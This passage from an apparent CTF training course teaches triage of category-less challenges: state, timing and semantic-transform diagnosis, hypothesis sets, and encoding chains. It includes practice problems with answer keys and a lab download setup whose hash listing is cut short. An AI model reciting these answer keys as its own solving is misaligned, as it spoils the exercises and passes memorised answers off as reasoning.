> **State dependence.** It isn't timing: the delay is explicitly reported as constant/undetectable, so question 2 fails. It isn't (purely) semantic transform: the output for the *identical* input changed between the first and second connection, which is precisely the test for question 1 — a pure fixed function of the input alone would have echoed the same guess back the second time too. The "already used" response means the service is remembering something across connections (e.g., a set of previously-seen guesses) and conditioning its reply on that memory.

> [!question] Novel transfer  
> You're handed a service that, on every connection, prints a short riddle built from a fresh random word, and immediately asks for an answer; replies are always instant and the riddle text is always visible and never a repeat of the exact rule in a help banner — you have to infer the mapping from several riddle/expected-answer pairs you can see across many connections. Which dimension, and why isn't it state dependence even though you need *multiple connections' worth of examples* to solve it?
>
> [!check]- Answer & Why  
> **Semantic transform.** It's tempting to call "needs multiple connections to solve" a sign of state dependence, but state dependence specifically means *the server's behavior toward you depends on your own prior actions in this interaction* — later outputs are conditioned on earlier ones in a feedback loop. Here, each connection is independent and memoryless: the server doesn't care whether you've connected before, and your input on connection 5 doesn't depend on what you sent on connection 3. What's actually happening is that *you*, the solver, are accumulating observations across independent trials to infer a fixed rule — that's exactly the semantic-transform workflow (learn the function from examples), just without a banner spelling the rule out for you.

> [!question] Spiral link to ch01.it02  
> Pwnvolution's challenge banner shows you the rule in plain, un-encoded English text (`GOOD - "..." -> "..."`). Once you've read and understood that rule, is there still a representation/encoding question left to answer about the `{...}`, `<...>`, `(...)` buffers themselves?
>
> [!check]- Answer & Why  
> Yes, and it's a smaller, separate question from the semantic-transform one. The *representation* is "a flat byte string with three kinds of bracket-delimited fields at arbitrary offsets" and the *encoding* is "none — the delimiter characters themselves (`{`,`}`,`<`,`>`,`(`,`)`) are excluded from the random filler bytes (`ignore_list`), so the field boundaries are unambiguous without any further decoding step." Recognizing that the fields need no decoding at all — just offset-finding — is still a representation/encoding-layer judgment from ch01.it02; it sits underneath the semantic-transform question (what rule applies to those fields) rather than replacing it. The two dimensions stack: you often answer a static question first, then a live one.

### Retention Anchors

- **Three questions, in order, for any live service:** (1) does identical input ever produce a different *outcome* across turns/connections → state dependence; (2) if not, does elapsed time (not content) carry the secret → timing channel; (3) if not, is it a fixed function you must learn from input/output pairs → semantic transform.
- **Causal edge — state dependence:** author wants multi-step protocol/session handling practice → later stage's content is withheld until an earlier stage's check passes (the-substitution-game: `See next level?` gated on `Level passed!`; TI-1337 Plus CE: restored session file gates what you can build next).
- **Causal edge — timing channel:** author wants you to stop trusting content alone → content is made deliberately uninformative (constant rejection string) while a loop's early-exit-on-mismatch makes elapsed time linear in matched-prefix length ($\Delta t \approx 1.2n$ in GammaSafe).
- **Causal edge — semantic transform:** author wants black-box rule inference practice → a fixed, often in-band-demonstrated rule is applied fresh each round with no memory and no clock dependence (Pwnvolution's canary-unchanged / change-differs / set-copies-src-to-dest rule, printed in the banner before you ever see a real buffer).
- **Refuted — "misc with a port is just decode-what-comes-back":** a live service must be interrogated by acting and re-observing; a static blob (in-a-pickle) is the only case where pure decoding suffices.
- **Refuted — "state and timing are the same because both involve change":** state dependence = server remembers a fact and conditions future behavior on it; timing channel = a secret rides the clock and needs no memory at all. A service can show either, both, or neither, independent of the other.
- **Generative vs. incidental:** nearly every service has *some* trivial state (attempt counters) and *some* nonzero timing — the diagnostic question is which dimension actually gates progress toward the flag, not whether state or timing exist at all.

## Generating a Hypothesis Set From a Cold Artifact

## Generating a Hypothesis Set From a Cold Artifact

### Advance Organizer

**Goal.** You are handed a challenge that fits no known category. Before running any tool, you produce a ranked list of 3–5 hypotheses. Each one names a mechanism dimension and points to a specific signal you can already see. Then you pick the cheapest experiment that separates them, and you settle the question with at most two dead ends.

**Terms, pre-trained.**

- **Artifact:** everything the challenge gives you: title, description, attached file, or a host and port.
- **Cold:** nothing labels it with a category.
- **Signal:** a visible fact about the artifact, such as a file extension, a word in the title, or the symbols in the first screenful.
- **Dimension:** one of five ways a mechanism can hide an answer: representation, encoding, state, timing, semantics.
- **Experiment:** any step that transforms, runs, or sends something. Reading is not an experiment.

**Refreshers.**

- ch01.it01: Misc has no native substrate, so the category name tells you nothing and the mechanism is what matters.
- ch00.it03: score each experiment by how many live hypotheses it removes, whichever result comes back.
- ch01.it03: state, timing, and semantics are the three behavioral dimensions. The artifact may remember things, react over time, or mean something other than what it looks like.

**Applies when:** you cannot name the category in one sentence. **Timebox for a novice:** 10 minutes to triage and write the set, 10 minutes per experiment, 45 minutes total.

**Stop and re-triage if:**

- you have used two dead ends;
- one experiment has run 15 minutes with no change in your set;
- any result matches none of your hypotheses. That means your set is missing a dimension, so add the surprising fact as a new signal and rebuild the set.

> [!question] Entry Prediction  
> Challenge "Eso Tape" ships one file, `priner.tb`. It opens as text and shows a mix of `#`, `%`, `+`, `-`, `&`, `*`. A teammate says "unreadable means encrypted, start XOR brute force." You have 45 minutes. Predict what goes wrong if you start there, and what you should write down first.
>
> > [!check]- Answer & Why  
> > The XOR plan acts on the first plausible hypothesis, chosen from one signal ("I can't read it"). That signal fits many mechanisms. The file also contradicts crypto: it contains only a handful of printable symbols, whereas a stream cipher's output has no reason to stay inside six keyboard symbols (the CTF01 "this is crypto" look). You would burn about 10 minutes of the timebox testing something the artifact already argues against. First write down every signal you can read for free: title, extension, wrapper, size, first screenful. Then map each to a dimension. A hypothesis list is useful before any tool runs, because it is built from signals that already exist.

### Conceptual Why + Worked Example

**Why a set, not a guess.** An elimination count only makes sense over several live hypotheses. With one hypothesis, every experiment either keeps it or kills it, and you learn nothing about which experiment was cheap. A set also forces you to check each hypothesis against all your signals, which catches contradictions like the one above.

**The artifact triage checklist** (all items are reading, none are experiments):

| # | Item | Where you read it | Feeds |
| --- | --- | --- | --- |
| 1 | Name and extension | Challenge title, file name | Representation, semantics |
| 2 | Wrapper: static file or live service? | Description, attachment list | State, timing |
| 3 | Size: tiny, ordinary, or gigantic? | Attachment size | Whether a person or a program produced it |
| 4 | Glance: first screenful, looked at but not transformed | Text viewer | Encoding, semantics |
| 5 | Description wording: nouns and verbs ("source code", "tape") | Challenge text | Semantics, state |
| 6 | Hints and point value | Challenge page | Cost of the intended path |

**Dimension-to-signal mapping:**

| Dimension | Typical signal you can read cold | Hypothesis shape |
| --- | --- | --- |
| Representation | Odd extension, "archive/disk/tape" words, file won't open as text | "The data is wrapped in a container I must unwrap" |
| Encoding | Text that looks like a notation rather than prose | "A message was re-spelled in another notation" |
| State | Host and port, words like "tape", "memory", "session" | "The thing remembers what I did to it" |
| Timing | Deadlines, "wait", "clock" in the description, or a live service | "When I act matters, not just what I do" |
| Semantics | "Language", "source code", "interpreter", operator-looking symbols | "The text is a program, and running it is the transform" |

```mermaid
flowchart TD
  A["Cold artifact: title, wrapper, size, glance, wording"] --> B["Write signals S1..Sn"]
  B --> C{"Map each signal to a dimension"}
  C --> H["Ranked set, 3-5 hypotheses, each with its signals"]
  H --> X["Pick experiment: most eliminations per minute"]
  X --> O{"Outcome"}
  O -->|"confirms"| D["Mechanism named"]
  O -->|"kills one"| K["Dead end +1, update set"]
  K -->|"dead ends under 2"| X
  K -->|"2 dead ends or surprise"| A
```

#### Worked example: "Eso Tape"

**Provenance.** This is a retired, publicly archived challenge. The CTFtime writeup says the zip held a single file, `priner.tb`, whose content was a mix of `#`, `%`, `+`, `-`, `&` and `*`. The writeup's author read the file name and extension as hints of an esoteric language and looked for one with "tape" in its name on the esolangs wiki list, finding TapeBagel as the third match. Source: CTFtime writeup 2563 (<https://ctftime.org/writeup/2563>). The attachment `rev80.zip` is referenced there; I did not re-check that the download is still live. The hypothesis set below is mine, built from those same signals, not the writeup author's. [ctftime](https://ctftime.org/writeup/2563)

**Step 1: read the signals (checklist items 1–6).**

| Signal | Value | Checklist item |
| --- | --- | --- |
| S1 | Title begins "Eso", ends "Tape" | 1 |
| S2 | Extension `.tb`, not a common format | 1 |
| S3 | Static file in a zip, no host/port | 2 |
| S4 | Opens as text; six symbols visible | 4 |
| S5 | Symbols look like operators, not prose | 4 |

Rationale: S3 costs nothing to read and removes a whole dimension. A static file cannot respond over time, so timing is out.

**Step 2: generate the set.**

| Rank | Hypothesis | Dimension | Signals for | Signals against |
| --- | --- | --- | --- | --- |
| H1 | File is a program in an obscure esoteric language | Semantics (with state: "tape") | S1, S2, S5 | none |
| H2 | Message re-spelled in a custom text notation | Encoding | S4, S5 | none |
| H3 | "Tape" means a tape-archive container to unwrap | Representation | S1 | S4: it opens as text |
| H4 | Crypto: opaque, so encrypted | (CTF01 signature) | "can't read it" | S4: only six printable symbols |

H3 and H4 both die from reading alone, with zero experiments.

> [!warning] Wrong hypothesis (H4), the evidence that kills it, and the misconception it corrects  
> H4 is the reflex "gibberish means crypto." It gets killed by S4 (six printable symbols) and S5 (operator-looking arrangement). The misconception it corrects: *the first plausible hypothesis should be pursued immediately.* H4 felt plausible on one signal, and chasing it would have cost about 10 minutes.

**Step 3: choose the experiment.** Two hypotheses remain live (H1, H2). The candidates are:

| Experiment | Cost | If result is positive | If result is negative |
| --- | --- | --- | --- |
| E1: look "tape" up in an esoteric-language list | ~5 min | H1 confirmed, H2 effectively out | H1 not killed, since the language may be unlisted; 5 min lost |
| E2: write a decoder for a guessed notation | 30+ min | H2 confirmed | Learns almost nothing |
| E3: read the file by hand | open-ended | Rarely | Rarely |

E1 wins on informal eliminations per minute. A miss is cheap, and a hit settles it. E2 is rejected because decoding families are the subject of ch02. For now, the symbols read like operators, not like a text alphabet.

**Step 4: resolve.** Per the writeup, E1 hit. Dead ends used: 0 of 2. If E1 had missed, that would be dead end 1, and the next move would be a second lookup with the other signals (extension `.tb`, symbols) before re-triage. Executing the language is mechanism-specific work beyond this unit. The writeup's author reports having written their own interpreter. A second writeup (<https://ctftime.org/writeup/2703>), likely of the same challenge [Inference], hints that off-the-shelf interpreters don't help and that operations write to the current index. That fits the "tape" state signal in H1. [ctftime](https://ctftime.org/writeup/2703)

**Commands for the glance and size** (base image `debian:12`, or `kalilinux/kali-rolling`; stock Debian 12 packages `file` 5.44 and `coreutils` 9.1 [Unverified against a fresh container; check with `dpkg -l file coreutils`]):

```bash
file priner.tb          # asks the type database; a text answer kills H3
wc -c priner.tb         # size in bytes, checklist item 3
head -c 300 priner.tb   # one screenful, looked at but not transformed
```

**Observed output:** none is claimed. This unit's author had no network and did not fetch the archive. What the glance showed (text, six symbols) is as reported in the cited writeup. Run the commands yourself and compare. All tools here are free; nothing licensed is needed.

### Faded Example

**Artifact (retired challenge, CTFtime writeup 15605, <https://ctftime.org/writeup/15605>):** a single file made of six distinct characters, `()[]+!`, whose writer judged the matching esolang to be JSFuck and noted that the file was gigantic. [ctftime](https://ctftime.org/writeup/15605)

Signals given: S1 six distinct characters, `()[]+!`; S2 gigantic size; S3 no service mentioned.

Fill in the blanks:

1. Which dimension is eliminated for free, and by which signal?
2. H1 (semantics: program in an esoteric language) is given. Add two more hypotheses from *different* dimensions, each with a signal for and against.
3. Choose one experiment, state its cost, and say what each outcome removes.
4. What does S2 (gigantic) suggest about how the file was produced, and how does that shift your experiment choice?

> [!question] Your turn  
> Write your answers before opening the key.
>
> > [!check]- Answer & Why
> >
> > 1. **Timing**, by S3. A static file cannot react over time. State is only implicated if the language itself has memory, which a lookup would reveal.
> > 2. A sample: **H2 Encoding**: the symbols are a custom re-spelling of a message. For: S1, since a six-symbol text is notation-like. Against: none yet. **H3 Representation**: the text is a wrapper around another file type. For: S2, since a big file could hold a payload. Against: S1, since six plain symbols don't look like a container. Other defensible hypotheses are fine, so long as they are in different dimensions and cite signals.
> > 3. E1: a lookup of the six-symbol set in an esoteric-language list, about 5 minutes. A hit makes H1 the winner and drops H2 and H3. A miss keeps H1 alive (unlisted languages exist) but costs only 5 minutes. Dead end 1 would be counted only if you then had to rebuild the set.
> > 4. [Inference] A hand-written puzzle would rarely be gigantic in six symbols. A size like that suggests a program generated it mechanically. So a translator already exists, and your cheapest move is *identification* (E1), not reading the file. Hand-decoding a gigantic file is the expensive path, and the writeup's author says as much.

### Boundary Conditions & Failure Modes

| Situation | Why the procedure bends | What to do |
| --- | --- | --- |
| Description is empty, file renamed | Few signals, so the ranking is flat | Still write 3 hypotheses. Pick the cheapest test and accept a lower hit rate. |
| All your hypotheses sit in one dimension | A set can fail by being narrow, not wrong | Force one hypothesis from a different dimension, even a long shot. |
| Output of a solved layer is itself unrecognized | Artifacts can nest (nested-encoding chain) | Treat each output as a new cold artifact and rerun triage. |
| Title is a decoy | A signal can mislead on purpose | Count signals. A hypothesis resting on one signal ranks below one resting on three. |
| The artifact is a live service | Connecting is itself an experiment, and may change state (state dependence) | Spend your first connection deliberately and write down what you saw. |

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem A (unassisted)  
> **Artifact:** Affinity CTF 2019 "F-word", Misc, 200 points (retired, CTFtime writeup 16403, <https://ctftime.org/writeup/16403>). The challenge gives no file. Its description is a block of text starting `^^^^!^^^^-A?--&`, made of `^`, `!`, `-`, `A`, `?`, `&` and `*`, and its title is "F-word."
>
> Do the following without tools:
>
> 1. List 3–5 hypotheses, each with a dimension and the signals for it.
> 2. Rank them.
> 3. Name the cheapest experiment and say what it eliminates.
> 4. State your stop-and-re-triage condition.
>
> > [!check]- Answer & Why  
> > A strong answer looks like this:
> >
> > - **H1 (semantics):** an esoteric-language program. The signals are the title, which is a pun, and operator-like symbols.
> > - **H2 (encoding):** the text is a substitution spelling of some other notation. It shares the same symbol signals.
> > - **H3 (representation):** the text hides something in its layout. This is weakest, with no signal beyond its being a block of text.
> > - **Crypto** is demoted, since the symbols are printable and sparse.
> >
> > The writeup's author thought immediately of Brainfuck, noting that the result did not match exactly because the syntax differed. That mismatch is itself a signal. It points toward "a *variant* with different symbols" and away from "wrong family" [Inference]. The final flag text in the writeup calls it a "BrainF" word variant, consistent with that reading.
> >
> > The cheapest experiment is a keyword lookup combining the title and the symbol groups, about 5 minutes. A hit confirms H1, and a miss costs one dead end. The stop condition is two dead ends, or 15 minutes with the set unchanged. **Why it matters:** your set should predict the near-miss before you hit it. [ctftime](https://ctftime.org/writeup/16403)

> [!question] Problem B (transfer to a new representation)  
> **Artifact:** Hack.lu 2013 CTF "Roboparty" (retired). The artifact is a *song*, not text. The writeup reports that the description says the robot is throwing up part of its source code, and mentions a "tenth roman musical." This led the team to suspect that the song was a program in an esoteric language based on music notes. They named Velato, Fugue and Musical-X as candidates, and the description wording helped them choose between them. Source: <https://secgroup.dais.unive.it/?p=5736>.  
> [unive](https://secgroup.dais.unive.it/?p=5736)  
> Build the hypothesis set. Which signal is *free*, and what is the cheapest first experiment?
>
> > [!check]- Answer & Why  
> > A good set includes:
> >
> > - **H1 (semantics):** music-based esoteric language. The signal is the description phrase "source code."
> > - **H2 (representation):** the audio signal itself hides data.
> > - **H3 (encoding):** tones or notes spell a message in a separate notation.
> > - State and timing are low-ranked, since no service or session is mentioned.
> >
> > The free signal is the **description wording**. Re-reading it costs zero tools, and the writeup says it moved the team. The cheapest experiment is a lookup of music-based esoteric languages, about 5 minutes. A hit narrows H1 to candidates, and a miss is dead end 1. **Why it generalizes:** the artifact was not text, and the same procedure worked because signals come from wording and wrapper before content.

### Retention Anchors

- **Decision triggers:**
  - No category after 60 seconds → run triage and write signals before touching any tool.
  - Only one hypothesis in your head → force two more from other dimensions.
  - A tool result surprises you → add it as a signal and rebuild the set.
- **Invariants:**
  - Reading is free and an experiment is not.
  - A hypothesis needs a named signal. No signal, no rank.
  - Every experiment is chosen by eliminations per minute, not by how interesting it is.
  - Dead ends are capped at two before re-triage.
- **Error traps:**
  - Chasing the first plausible idea. Crypto-on-gibberish is the classic case.
  - Treating the list as post-mortem tooling. It is a pre-tool plan.
  - A one-dimension set.
  - Trusting a title as a decoy-proof signal.

## Chapter 1 Synthesis: The Dimension Framework: From Category to Mechanism

This chapter replaced "what category is this?" with "what mechanism is at work?" The four units form one pipeline: reframe the challenge (Unit 1), identify what the bytes are and how they are wrapped (Unit 2), identify how a live service behaves (Unit 3), and turn all of it into a ranked, falsifiable plan before touching a tool (Unit 4).

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Category-less challenge<br/>(Unit 1: Misc has no native substrate)"] --> B["Artifact-first triage<br/>read, never execute"]
    B --> C{"Static file<br/>or live service?"}

    C -->|"Static file"| D["No state, no timing<br/>fewer dimensions"]
    C -->|"Live service"| E["Behavioral dimensions<br/>(Unit 3)"]

    D --> F["Representation vs Encoding<br/>(Unit 2)"]
    F --> G["Peel one layer<br/>decoder accepts = layer exists"]
    G --> H{"Purposeful structure<br/>after peel?"}
    H -->|"Yes: evidence"| I["Peel again or identify<br/>final representation"]
    H -->|"No: clean decode only<br/>is NOT evidence"| J["Kill the hypothesis,<br/>or just the slice if unaligned"]
    I --> G

    E --> K{"1. Same input,<br/>different outcome?"}
    K -->|"Yes"| L["State dependence<br/>multi-step protocol"]
    K -->|"No"| M{"2. Does elapsed time<br/>carry the secret?"}
    M -->|"Yes"| N["Timing channel<br/>delta-t proportional to matched prefix"]
    M -->|"No"| O["3. Semantic transform<br/>learn fixed rule from I/O pairs"]

    D --> P["Hypothesis set (Unit 4)<br/>named signal per hypothesis,<br/>at least 2 dimensions"]
    L --> P
    N --> P
    O --> P
    J --> P
    P --> Q["Cheapest decisive experiment<br/>(eliminations per minute)"]
    Q --> R{"Surprise or dead end?"}
    R -->|"Surprise: add as signal"| P
    R -->|"2 dead ends"| S["Re-triage from scratch"]
    S --> B
    R -->|"Confirmed"| T["Stop condition reached,<br/>not endless exploration"]
```

### Side-by-Side Discrimination Table

| Confusable pair | Use A when... | Use B when... | Failure mode if confused |
| --- | --- | --- | --- |
| **Representation vs Encoding** | Asking *what the thing is* (JPEG, pickle, text) | Asking *how it is wrapped* (base64, hex, layers) | Treating them as one question: a base64 layer hides a JPEG, and stopping at "it's base64" misses it |
| **One peel vs a chain** | The output shows purposeful structure (magic bytes, readable words, repeated patterns) | The output is itself valid-looking encoded text (Hex64's alternating hex and base64) | Treating a successful decode as final, when the decoder only proved that one layer exists |
| **Clean decode vs purposeful structure** | Never use a clean decode as evidence on its own | Use structure that random bytes would not produce (16 identical instructions vs a random-text maximum of 3) | Accepting a guess because the decoder did not error; random letters pass both decode and disassembly |
| **Rejected slice vs rejected hypothesis** | The decode failed on an *unaligned or clipped slice* (base64 needs groups of 4) | The decode failed on a *properly aligned, complete* input | Abandoning a correct hypothesis because you fed it a bad slice |
| **State dependence vs timing channel vs semantic transform** | State: identical input gives a different *outcome* across turns or connections | Timing: outcomes are identical but *elapsed time* varies with content; semantic: outcomes are stable and the rule is a fixed function of the input | Skipping the order of questions: timing looks like noise to a content-only reader, and a transform looks like state if you ignore the in-band rule |
| **Live service vs static blob** | Live service: act and re-observe (interrogate it) | Static blob (in-a-pickle): decoding alone suffices | "Misc with a port is just decode-what-comes-back" leaves state, timing and rules undiscovered |
| **Reading vs experimenting** | Reading and triage are free: do them first | Experiments cost time: run only the one with the most eliminations per minute | Reaching for an interesting tool first, such as crypto attacks on gibberish |
| **Hypothesis with a signal vs without** | A named signal exists, so rank it | No signal, no rank: it is a guess | A one-dimension list or a title-trusting list that collapses on the first decoy |

### Interleaved Practice Set

> [!question] Problem 1  
> You receive a 400-byte text file. It has no extension and nothing in the filename hints at a category. After 60 seconds you have no idea what it is. A teammate says, "It's Misc, so it's probably a grab-bag trick; let's try every tool we know and see what sticks." (a) What should you do instead? (b) Name two hypotheses from *different* dimensions you would force yourself to write down before running anything.

> [!check]- Answer & Why  
> **(a)** Run artifact-first triage and write down signals (length, character set, line structure, repeated patterns) before touching a tool. Reading is free and experiments are not. The "grab-bag" claim is refuted: the method (signals, hypotheses, cheap experiments) transfers across mechanisms.
>
> **(b)** Because it is a static file, state and timing are ruled out, so the remaining dimensions are about representation and encoding. For example: (1) the file is an encoded layer (base64 or hex) wrapping another representation, signal: restricted character set and length divisible by 4; (2) the file is plain text in a different representation (for instance, a structured format or a cipher-looking text), signal: line structure or word-like fragments. Each hypothesis needs a named signal, or it gets no rank.
>
> **Why:** this combines the Unit 1 causal chain (static form gives fewer dimensions, a shorter list, a decisive cheap experiment) with Unit 4's rule of forcing at least two hypotheses from different dimensions.

> [!question] Problem 2  
> You decode a suspicious string as base64 and the decoder returns without error. The output is 40 bytes of unreadable data. A teammate declares, "The decoder accepted it, so base64 is confirmed and we're done peeling." You run a disassembler on the output and it produces a clean listing with a few different-looking instructions. (a) Is either the clean decode or the clean disassembly evidence of anything? (b) What would count as evidence? (c) What is the next sensible step if the output is itself text that looks hex-encoded?

> [!check]- Answer & Why  
> **(a)** No. Random letters pass both a base64 decode (if the alphabet and length fit) and a disassembler. A tool not erroring is not confirmation.
>
> **(b)** Purposeful structure that random data would not produce, for example a run of 16 identical instructions where random text tops out around 3, or recognizable magic bytes, or readable words.
>
> **(c)** Peel again. Encoders accept any bytes and emit bytes, so the output can be wrapped again (Hex64's alternating hex and base64 layers). A decoder accepting a string proves that layer exists, not that you are done. Layers are undone in reverse order of wrapping.
>
> **Why:** this blends Unit 1's evidence rule with Unit 2's chain concept. Also note the artifact caution: you identify the mechanism by reading and stop, rather than executing anything.

> [!question] Problem 3  
> A service on a port always answers `Wrong.` to every guess, never varying its text. Your first attempt sends the same wrong guess five times and gets identical outcomes each time. Your second attempt sends guesses starting with different first characters and you notice responses take roughly the same time for most, but noticeably longer for one first character. (a) Walk through the three behavioral questions in order and say which dimension applies. (b) Why is "just decode what comes back" the wrong model here? (c) What should be your stop condition?

> [!check]- Answer & Why  
> **(a)** Question 1, does identical input ever produce a different *outcome* across turns or connections? No, five identical outcomes, so state dependence is not indicated. Question 2, does elapsed time (not content) carry the secret? Yes: content is deliberately uninformative (a constant rejection string) while time varies with the guess, which is the signature of a loop with early exit on mismatch, where elapsed time grows roughly linearly with the length of the matched prefix. This is a timing channel. Question 3 (semantic transform) is never reached because question 2 already answered.
>
> **(b)** A live service must be interrogated by acting and re-observing. The response text contains nothing to decode; the information is in the elapsed time. Only a static blob like in-a-pickle is solved by pure decoding.
>
> **(c)** Stop when the experiment yields a decisive result: the time delta consistently identifies the matched character at each position, and the recovered prefix is confirmed by a different outcome. The stop condition is a decisive confirmation, not endless exploration. Cap dead ends at two before re-triage.
>
> **Why:** this combines Unit 3's ordered questions and timing edge with Unit 4's experiment-selection and stop rules.

> [!question] Problem 4  
> Three scenarios, each with a hypothesis list. Identify the flaw in each. (A) File challenge titled "Crypto Warmup" containing apparent gibberish; the list is only "RSA, AES, XOR key reuse." (B) Service that prints a rule in its banner (`canary unchanged / changed differs / set copies src to dest`) and then asks you to produce an output for a fresh buffer each round; the list is only "state dependence: it remembers my previous round." (C) After a tool unexpectedly returns a PNG header from a decoded blob, the team keeps the original three-hypothesis list unchanged.

> [!check]- Answer & Why  
> **(A)** A one-dimension list, and it trusts a title as a decoy-proof signal. Crypto-on-gibberish is the classic first-plausible-idea trap. Force at least two more hypotheses from other dimensions (an encoding chain, a different representation) and rank only those with a named signal.
>
> **(B)** The rule is demonstrated in-band and applied fresh each round, with no memory and no clock dependence, so this is a semantic transform, not state dependence. Ask the three questions in order: identical input never produces a different outcome here, so question 1 fails; question 2 shows no timing signal; question 3 fits.
>
> **(C)** A surprising tool result must be added as a signal and the hypothesis set rebuilt. A PNG header is purposeful structure and changes the ranking, probably pointing to a representation hidden under an encoding layer.
>
> **Why:** this interleaves Unit 4's error traps and decision triggers with Unit 3's dimension questions and Unit 2's representation/encoding distinction.

### Novel Transfer Challenge

> [!question] Novel Transfer Challenge  
> You are given a single downloaded file, `relay.dat`, and a service on a port described only as "the relay." The file is 2,000 characters long, uses only the characters `0-9a-f`, and has no line breaks. The service, when you connect, replies `ACK` to anything you send on a fresh connection. After you send the exact string `HELLO`, it replies `ACK` but now accepts a second message; if you send `PING` as the second message it replies `PONG`, whereas `PING` on a fresh connection replies `ACK`. There is no title hint for a category. Design your plan: (1) what you do in the first minute, (2) a hypothesis set with at least two dimensions and a named signal for each, (3) the first cheapest experiment for *each* of the file and the service and why, (4) what would count as evidence versus non-evidence, (5) when you stop or re-triage. Do not execute anything from the file.

> [!check]- Answer & Why  
> **(1) First minute:** artifact-first triage with no tools beyond reading. Note the file's length and character set (hex alphabet, even length), no line structure, and record the service's observed behavior as signals. Write the signals down before running anything.
>
> **(2) Hypothesis set (all with named signals):**
>
> - *File is hex-encoded bytes (encoding layer over some representation).* Signal: only `0-9a-f` and even length (2,000 is even).
> - *File wraps further layers (a chain, such as hex around base64).* Signal: unknown until the first peel; the hypothesis is a plan, not a claim.
> - *Service is state dependent.* Signal: identical input (`PING`) produces different outcomes (`ACK` vs `PONG`) depending on prior turn. This is already observed, which makes it the strongest-ranked hypothesis.
> - *Service has a timing channel or a semantic transform.* Weak signals so far (constant `ACK` text could hide a timing channel); keep as lower-ranked and only test if the first experiments fail.
>
> **(3) Cheapest decisive experiments:**
>
> - *File:* hex-decode it as a read-only operation and inspect the result for purposeful structure (magic bytes, readable text, or another encoded alphabet). This is cheap and eliminates several hypotheses at once. Remember: a clean decode alone is not evidence, so judge the *output's structure*, and if it looks like another encoded layer, peel again in reverse order.
> - *Service:* repeat the `HELLO`, then `PING` sequence and a fresh-connection `PING` to confirm the gating is reproducible. This is the next-cheapest experiment and cleanly decides state dependence. Following the state-dependence pattern (a later stage's content is withheld until an earlier check passes), map out which messages unlock further stages by acting and re-observing.
>
> **(4) Evidence vs non-evidence:** The hex decoding without an error is non-evidence (the hex alphabet makes almost any such string decodable). Purposeful structure in the decoded output, such as a recognizable header or repeated patterns random data would not produce, is evidence. For the service, a reproducible difference in *outcome* for identical input is evidence of state dependence; the constant `ACK` text on its own is non-evidence in either direction.
>
> **(5) Stop and re-triage:** Stop when the mechanism of each part is identified with a confirming result (for the service, the stage gating is mapped; for the file, the final representation is reached and recognized by structure). If two dead ends occur on a track, re-triage from the signals, adding any surprise as a new signal. Never execute anything from the file; identify what it is and stop there.
>
> **Why:** this requires every unit: the category-less, artifact-first framing (Unit 1), representation vs encoding and the chain rule (Unit 2), the ordered behavioral questions that rank state dependence above timing and transform (Unit 3), and signal-backed hypothesis sets with eliminations-per-minute experiment choice and dead-end caps (Unit 4).


# Representation and Encoding in Practice

## Recognizing Encoding Chains: Charset, Structure, and Magic Bytes as Evidence

## Recognizing Encoding Chains: Charset, Structure, and Magic Bytes as Evidence

### Advance Organizer

**Goal.** You are given a file or string that fits no known category. You list a few structural explanations, run the cheapest test that separates them, and peel to the answer with **no more than two dead ends**.

**What you already have**

- **Representation vs encoding (ch01.it02):** the representation is what the thing *is* (a message, an image), and the encoding is how it is *wrapped* for storage or transport.
- **Hypothesis set (ch01.it04):** before decoding anything, write two to four explanations of the artifact, each with a test that could kill it.

"Misc" does not mean "whatever is left". Rank the mechanism dimensions every time. For a file sitting on disk, **representation** and **encoding** come first. **State** and **timing** rank last, because nothing is running that could remember or delay anything. **Semantics** (meaning) comes into play when decoding produces a readable riddle.

**When this procedure applies:** you hold static data and suspect it is wrapped in one or more layers (a nested-encoding chain).

**Words used in this unit**

| Term | Plain meaning |
| --- | --- |
| Byte | A number from 0 to 255, the unit files are made of |
| Hex | Base-16 notation (`0-9`, `a-f`); two characters write one byte |
| Printable / ASCII | Bytes that display as ordinary keyboard characters |
| Base32, Base64 | Ways to write any bytes using 32 or 64 safe characters, with `=` as end padding |
| Percent-encoding | A byte written as `%` plus two hex characters, as in web addresses |
| Compression | Rewriting data to take less space (gzip, bzip2, xz are formats) |
| Offset | Position in a file, counted from 0 |
| Exit status | The number a command returns; 0 means it reported success |

**Three new ideas**

1. **Charset signature:** the set of distinct characters present, which narrows which text encoding could have produced them.
2. **Magic-byte (file-signature) check:** many formats start with fixed bytes that decoders rely on to recognize them.
3. **Entropy as evidence (informal):** how unpredictable the data *looks*, judged by rough checks and not by a formula.

**Lab setup**

All artifacts come from past competitions, mirrored in the public [ctf-archives](https://github.com/sajjadium/ctf-archives) repository and pinned to one commit.

| Label | Environment used for the outputs shown |
| --- | --- |
| **D** | Debian 12.15 `bookworm-slim` (official root filesystem from [debuerreotype](https://github.com/debuerreotype/docker-debian-artifacts), imported into Docker): coreutils 9.1-1, grep 3.8-5, perl-base 5.36.0-7+deb12u4, libc-bin 2.36-9+deb12u14 |
| **U** | **Ubuntu 24.04.5, not Debian or Kali:** file 1:5.45-3build1, coreutils 9.4-3ubuntu6.3, grep 3.11-4build1, gzip 1.12-1ubuntu3.2, bzip2 1.0.8-5.1ubuntu0.1, xz-utils 5.6.1+really5.4.5-1ubuntu0.4, unzip 6.0-28ubuntu4.1, perl-base 5.38.2-3.2ubuntu0.7, poppler-utils 24.02.0-1ubuntu9.11 |

Debian's package mirror was unreachable while this unit was prepared, so blocks needing extra packages ran on **U**. The Debian equivalent is `apt-get install -y file bzip2 xz-utils unzip poppler-utils`; that route was not tested.

Fetch once (**U**, curl 8.5.0-2ubuntu10.16):

```bash
mkdir -p lab && cd lab
B=https://raw.githubusercontent.com/sajjadium/ctf-archives/5bc289a4df1304c05effa7dfe63635511b2f5afb/ctfs
curl -fsSLo enc.txt        $B/1337UP/2023/misc/Encoding/enc.txt
curl -fsSLo matryoshka.txt $B/CyberLeague/2025/misc/Matryoshka/matryoshka.txt
curl -fsSLo layers.zip     $B/1337UP/2024/misc/Layers/layers.zip
curl -fsSLo inception      $B/BYUCTF/2026/misc/Inception/inception
curl -fsSLo YouStoopid.txt $B/BlueHens/2023/crypto/Unencode_The_Flag/YouStoopid.txt
sha256sum *
```

Observed:

```text
6d0039d29065890599f5d115fd493ce5859f909468901016c4931956f7f86621  YouStoopid.txt
eca84f45eaaf782a5ccf69b04e5f4235834b60969e98f2e2ed9b704b13a9b6f9  enc.txt
c30324704744987dd82aa506b3bb2fa42c8525aa2a037c97130cc969855d7ee2  inception
2d4a0ade4eecf40f85d351c3b4c67b556144eb8060213b03eaeb569feb199661  layers.zip
